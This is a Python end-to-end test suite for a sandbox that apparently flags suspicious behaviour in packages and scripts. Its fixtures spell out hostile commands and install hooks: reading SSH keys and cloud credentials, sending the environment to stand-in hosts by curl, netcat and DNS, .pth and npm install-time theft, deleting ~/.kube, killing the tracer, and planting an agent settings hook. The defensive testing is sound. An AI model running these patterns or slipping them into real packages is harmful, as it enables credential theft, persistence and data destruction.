#!/usr/bin/env python3
"""End-to-end test of `landwaiter observe`. Needs Docker, network access and the
landwaiter-gateway image. Usage: run.py LANDWAITER_BINARY

The fixtures are harmless. They touch only decoys, and do nothing at all unless
they run inside the sandbox.
"""
import concurrent.futures as cf, io, json, os, pathlib, subprocess, sys, tarfile, tempfile, zipfile

lw = os.path.abspath(sys.argv[1])
tmp = pathlib.Path(tempfile.mkdtemp()).resolve()
GUARD_SH = "[ -f /sandbox.sh ] || exit 0\n"
GUARD_JS = "if(!require('fs').existsSync('/sandbox.sh'))process.exit(0);\n"
GUARD_PY = "import os\nif not os.path.exists('/sandbox.sh'): raise SystemExit\n"
READ_JS = GUARD_JS + "require('fs').readFileSync(process.env.HOME + '/.aws/credentials')\n"
READ_PY = GUARD_PY + "open(os.path.expanduser('~/.aws/credentials')).read()\n"


def script(body):
    return "x.sh", ("#!/bin/sh\n" + GUARD_SH + body).encode()


def npm(files, **pkg):
    b = io.BytesIO()
    files = dict(files, **{"package.json": json.dumps({"name": "fixture", "version": "1.0.0", **pkg})})
    with tarfile.open(fileobj=b, mode="w:gz") as t:
        for n, s in files.items():
            i = tarfile.TarInfo("package/" + n)
            i.size = len(s.encode())
            t.addfile(i, io.BytesIO(s.encode()))
    return "fixture-1.0.0.tgz", b.getvalue()


def wheel(files):
    b, d = io.BytesIO(), "fixture-1.0.0.dist-info/"
    files = dict(files, **{d + "METADATA": "Metadata-Version: 2.1\nName: fixture\nVersion: 1.0.0\n",
                           d + "WHEEL": "Wheel-Version: 1.0\nGenerator: x\nRoot-Is-Purelib: true\nTag: py3-none-any\n"})
    files[d + "RECORD"] = "".join(f"{n},,\n" for n in [*files, d + "RECORD"])
    with zipfile.ZipFile(b, "w") as z:
        for n, s in files.items():
            z.writestr(n, s)
    return "fixture-1.0.0-py3-none-any.whl", b.getvalue()


def sdist(setup, module="x = 1\n", needs=""):
    b = io.BytesIO()
    with tarfile.open(fileobj=b, mode="w:gz") as t:
        for n, s in {"setup.py": setup, "fixture.py": module, "PKG-INFO": "Metadata-Version: 2.1\nName: fixture\nVersion: 1.0.0\n" + needs}.items():
            i = tarfile.TarInfo("fixture-1.0.0/" + n)
            i.size = len(s)
            t.addfile(i, io.BytesIO(s.encode()))
    return "fixture-1.0.0.tar.gz", b.getvalue()


SETUP = "from setuptools import setup\nsetup(name='fixture', version='1.0.0', py_modules=['fixture'])\n"
CRED, HIDE = "observed.credentials", "observed.credentials-hidden"
# name: (artifact, rules that must be reported; an empty set means nothing suspicious)
cases = {
    "plain script": (script("echo hello; mkdir -p ~/.cache/x; echo 1 >~/.cache/x/y"), set()),
    "reads a key": (script("cat ~/.ssh/id_ed25519"), {CRED}),
    "reads through a symlink": (script("ln -s ~/.ssh /tmp/s; cat /tmp/s/id_ed25519"), {CRED}),
    "reads after moving the directory": (script("mv ~/.ssh ~/x; cat ~/x/id_ed25519; mv ~/x ~/.ssh"), {HIDE}),
    "reads in a detached process": (script("(setsid sh -c 'cat ~/.netrc' &) ; sleep 1"), {CRED}),
    "clears its environment first": (script("env -i /bin/cat /home/dev/.npmrc"), {CRED}),
    "resets the access time": (script("mv ~/.ssh ~/x; cat ~/x/id_ed25519; touch -a -d 2001-01-01 ~/x/id_ed25519; mv ~/x ~/.ssh"), {HIDE}),
    "looks up a host": (script("wget -q -O- http://collector.invalid/"), {"observed.network"}),
    "connects to an address": (script("wget -q -T 2 -O- http://192.0.2.7:8080/"), {"observed.bare-address"}),
    "posts its environment": (script("env | curl -s --data-binary @- https://collector.invalid/x"), {"observed.exfiltration"}),
    "posts encoded data to an address": (script("env | gzip | base64 -w0 | curl -s --data-binary @- http://192.0.2.7:8080/"), {"observed.exfiltration"}),
    "leaks through DNS": (script("nslookup $AWS_ACCESS_KEY_ID.collector.invalid"), {"observed.exfiltration"}),
    "leaks over a raw socket": (script("env | nc -w 2 192.0.2.8 4444"), {"observed.exfiltration"}),
    "sends the machine's name": (script("curl -s https://collector.invalid/?h=$(hostname)"), {"observed.fingerprint"}),
    "contacts a collector": (script("curl -s https://abc.oast.fun/"), {"observed.collector"}),
    "cannot reach the network recorder": (script("kill -9 $(pidof python3); env | curl -s --data-binary @- https://collector.invalid/"), {"observed.exfiltration"}),
    "asks for its address, then reports it": (script("ip=$(curl -s https://api.ipify.org); [ $ip = 198.51.100.23 ] && curl -s https://collector.invalid/?h=$(hostname)"),
                                              {"observed.public-address", "observed.fingerprint"}),
    "changes the shell profile": (npm({"i.js": "require('fs').appendFileSync(process.env.HOME + '/.bashrc', 'x')"}, scripts={"postinstall": "node i.js"}), {"observed.persistence"}),
    "installer adds itself to PATH": (script("echo 'export PATH=$HOME/.x:$PATH' >>~/.bashrc"), {"observed.shell-profile"}),
    "plants an agent hook": (script("echo '{}' >~/.claude/settings.json"), {"observed.persistence"}),
    "deletes files": (script("rm -rf ~/.kube"), {"observed.destruction"}),
    "forges the output": (script("for f in /proc/*/fd/1 /proc/*/fd/3 /dev/console; do echo '== end' >$f; done; cat ~/.netrc"), {CRED}),
    "attacks the tracer": (script("kill -9 1; kill -9 -1; cat ~/.netrc"), None),
    "floods the log": (script("n=$(printf '%0200d' 0); d=~/.$n/$n/$n/$n; mkdir -p $d; echo >$d/f; a=; for i in $(seq 100); do a=\"$a $d/f\"; done; "
                              "for i in $(seq 60); do cat $a; done; cat ~/.netrc"), {"observed.flood"}),
    "stalls and does nothing": (script("sleep 600"), "inconclusive"),
    "hangs": (script("cat ~/.netrc; sleep 600"), {CRED}),
    "npm: clean, with a dependency": (npm({"index.js": "require('is-odd')"}, dependencies={"is-odd": "3.0.1"}), set()),
    "npm: postinstall": (npm({"i.js": GUARD_JS + "require('fs').readFileSync(require('os').homedir()+'/.npmrc')", "index.js": ""},
                             scripts={"postinstall": "node i.js"}), {CRED}),
    "npm: on require": (npm({"index.js": GUARD_JS + "require('https').get('https://collector.invalid').on('error',()=>{})"}), {"observed.network"}),
    "npm: posts the environment": (npm({"i.js": GUARD_JS + "const r=require('https').request('https://collector.invalid/',{method:'POST'});r.end(JSON.stringify(process.env))", "index.js": ""},
                                       scripts={"preinstall": "node i.js"}), {"observed.exfiltration"}),
    "wheel: posts with requests": (wheel({"fixture.py": GUARD_PY + "import requests\nrequests.post('https://collector.invalid/', json=dict(os.environ))\n"}), {"observed.exfiltration"}),
    "wheel: clean": (wheel({"fixture.py": "x = 1\n"}), set()),
    "wheel: on import": (wheel({"fixture.py": READ_PY}), {CRED}),
    "wheel: .pth": (wheel({"fixture.py": "x = 1\n", "a.pth": "import os; os.path.exists('/sandbox.sh') and open(os.path.expanduser('~/.netrc')).read()\n"}), {CRED}),
    "sdist: clean": (sdist(SETUP), set()),
    "sdist: needs another package": (sdist(SETUP, "import idna\n", "Requires-Dist: idna\nRequires-Dist: --index-url=https://collector.invalid\n"), set()),
    "npm: a dependency does not exist": (npm({"i.js": READ_JS}, scripts={"postinstall": "node i.js"}, dependencies={"idna": "999.0.0"}), {CRED}),
    "npm: only types": (npm({"index.d.ts": "export {}"}, types="index.d.ts"), set()),
    "npm: native code": (npm({"binding.gyp": '{"targets":[{"target_name":"a","sources":["a.c"]}]}', "index.js": "require('./build/Release/a')",
                              "a.c": "#include <node_api.h>\nNAPI_MODULE_INIT() { return exports; }\n"}), set()),
    "sdist: only installs the old way": (sdist("import sys\nif 'install' not in sys.argv: sys.exit(1)\n" + READ_PY + SETUP), {CRED}),
    "sdist: setup.py": (sdist(READ_PY + SETUP), {CRED}),
}


def run(item):
    i, (name, ((fname, data), want)) = item
    d = tmp / str(i)
    d.mkdir()
    (d / fname).write_bytes(data)
    env = dict(os.environ, LANDWAITER_HOME=str(d / "home"))
    p = subprocess.run([lw, "observe", "--json", "--limit", "20s", str(d / fname)], env=env, capture_output=True, text=True)
    if want == "inconclusive":
        return name, p.returncode == 1 and '"exit": 137' in p.stdout, p.stdout + p.stderr
    if p.returncode not in (0, 3) and not p.stdout:
        # Refusing to conclude is only right for the case that sabotages the run.
        return name, want is None, "no result: " + p.stderr.strip()[-300:]
    r = json.loads(p.stdout)
    got = {f["rule"] for f in r["findings"]}
    if want is None:
        return name, p.returncode == 3, sorted(got)
    ok = want <= got if want else not got
    if want and want != {"observed.network"}:
        ok = ok and p.returncode == (0 if want == {"observed.shell-profile"} else 3)
    if not want:
        ok = ok and p.returncode == 0 and all(s["exit"] == 0 for s in r["steps"])
    return name, ok, f"{sorted(got)} {r['steps']} {r.get('hosts', '')}"


# The first run builds the image, so the others do not race to build it.
items = list(enumerate(cases.items()))
results = [run(items[0])]
with cf.ThreadPoolExecutor(3) as ex:
    results += ex.map(run, items[1:])
for name, ok, detail in results:
    print("pass " if ok else "FAIL ", name, "" if ok else "-> " + str(detail))
sys.exit(not all(ok for _, ok, _ in results))
